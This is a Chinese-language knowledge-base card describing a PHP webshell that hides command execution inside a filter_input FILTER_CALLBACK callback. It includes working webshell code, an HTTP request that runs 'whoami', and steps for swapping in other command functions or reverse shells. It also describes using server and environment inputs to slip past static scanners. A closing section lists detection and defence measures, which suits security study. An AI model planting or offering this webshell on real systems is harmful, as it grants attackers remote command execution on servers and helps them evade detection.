---
id: web-php-rce-filter-input-filter-callback-webshell
title: PHP 免杀 webshell：filter_input 配 FILTER_CALLBACK 由 PHP 隐式调用自定义回调执行命令
type: scenario
domain: web
path: web/php/rce
technique: php-filter-input-filter-callback-webshell
tags:
- php
- rce
- webshell
- defense-evasion
- filter-input
- filter-callback
- input-channel
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1034
  verified_at: '2026-12-10T08:56:43+08:00'
  notes: 已对照原文与图05核对：filter_input(INPUT_GET,k1n9,FILTER_CALLBACK,options=nn0nkey) 隐式回调执行 system，?k1n9=whoami 回显与原文一致；卡内无 sources/URL/作者/文章ID，路径合法；原文未给版本区间，未设 affected_versions。未验证点：未实机执行 PoC。
url: /docs/web/php/rce/web-php-rce-filter-input-filter-callback-webshell/
draft: false
kb_aliases:
- FILTER_CALLBACK webshell
- filter_input 回调执行
- filter_input system 变体
- INPUT_SERVER 传参
- 非常规输入源免杀
---

## 一句话结论

PHP 可用 `filter_input(INPUT_GET, 'k1n9', FILTER_CALLBACK, ['options' => 'nn0nkey'])` 让 PHP 在读取请求参数时自动以参数值为实参调用 `nn0nkey()`，而 `nn0nkey($a)` 内部执行 `system("$a")`；源码中没有 `system($_GET[...])` 这类直接形态，命令执行被藏在过滤器回调里，输入值经 URL 参数 `k1n9=whoami` 传入即执行并回显。

## 原理

- `filter_input($type, $var_name, $filter, $options)` 按 `$type`（`INPUT_GET`/`INPUT_POST`/`INPUT_COOKIE`/`INPUT_SERVER`/`INPUT_ENV`）读取外部变量并应用过滤器。
- 当 `$filter = FILTER_CALLBACK` 时，PHP 会把读到的值交给 `$options['options']` 指定的回调函数处理——回调可以是函数名字符串或闭包。因此 `filter_input(..., FILTER_CALLBACK, ['options' => 'nn0nkey'])` 等价于“读取参数 k1n9，然后调用 `nn0nkey(值)`”。
- 回调 `nn0nkey($a)` 内部执行 `system("$a")`，即参数值被当作命令执行；响应回显命令输出（原文截图为 `whoami` 结果 `ljl\86135`）。
- 免杀点：危险调用不写成“从 `$_GET` 直接进入 system”的三元组，而是拆成“filter_input 取参 + 回调函数内 system”；`INPUT_SERVER`/`INPUT_ENV` 还可读取服务端变量作为替代输入源，静态特征扫描更易漏报。

## 触发条件

- PHP 未禁用 `filter_input` 与 `FILTER_CALLBACK`（默认可用）。
- webshell 中定义了可执行命令/文件操作的回调函数，且命令函数未被 `disable_functions` 禁用。
- 攻击者能访问该 PHP 文件并控制对应参数（GET/POST/COOKIE 等）。
- 若回调名来自用户可控输入，则会升级为任意函数调用（本场景回调为攻击者自己编写，属 webshell 构造）。

## 利用步骤

1. 写入 webshell：

   ```php
   <?php
   function nn0nkey($a){ echo system("$a"); }
   $res = filter_input(INPUT_GET, 'k1n9', FILTER_CALLBACK, array('options' => 'nn0nkey'));
   ?>
   ```

2. 访问 `http://target/1.php?k1n9=whoami`，PHP 读取 `k1n9` 后调用 `nn0nkey('whoami')`，页面回显执行结果。
3. 替换参数值执行其他命令；回调内换成 `passthru/shell_exec/exec` 或文件读写、反弹命令等。
4. 也可用 `INPUT_SERVER`/`INPUT_ENV` 型参数或 `$_SERVER` 请求头值作为输入源，规避只关注 GET/POST 的检测。

## PoC

```php
<?php
function nn0nkey($a){
    echo system("$a");
}
$res = filter_input(INPUT_GET, 'k1n9', FILTER_CALLBACK, array('options' => 'nn0nkey'));
?>
```

```http
GET /1.php?k1n9=whoami HTTP/1.1
Host: target
```

## 变体与关联

- 同族“非常规输入源/隐式调用”webshell：`get_meta_tags` 从 HTML meta 取函数名与参数（[[web-php-rce-get-meta-tags-meta-tag-function-call]]）；`getallheaders()` 以请求头名/值为函数名与参数（[[web-php-rce-eval-getallheaders-no-param-function-call]]）；`get_defined_vars` 走 `$_FILES` 文件名通道（[[web-php-rce-no-param-get-defined-vars-files-channel]]）。
- 变体：`FILTER_CALLBACK` 的 `options` 若可由用户控制，可直接指定任意函数名形成任意函数调用；`INPUT_SERVER`/`INPUT_ENV` 可把输入源扩展到环境与请求头。
- 边界：`disable_functions` 禁用 system 等函数、filter 扩展缺失、或参数名/回调名被查杀规则覆盖时失效。

## 检测与防御

- 检测：静态扫描 `filter_input(` 与 `FILTER_CALLBACK` 组合，尤其是 `options` 指向同文件自定义函数且函数体内含 system/exec/file 操作；动态上关注同一请求先读参数再执行系统命令的调用链。
- 防御：`disable_functions` 禁用命令执行函数；webshell 查杀规则覆盖 `FILTER_CALLBACK`+回调函数组合；上传目录禁止执行；最小权限运行 PHP，限制 system 类函数与危险扩展。
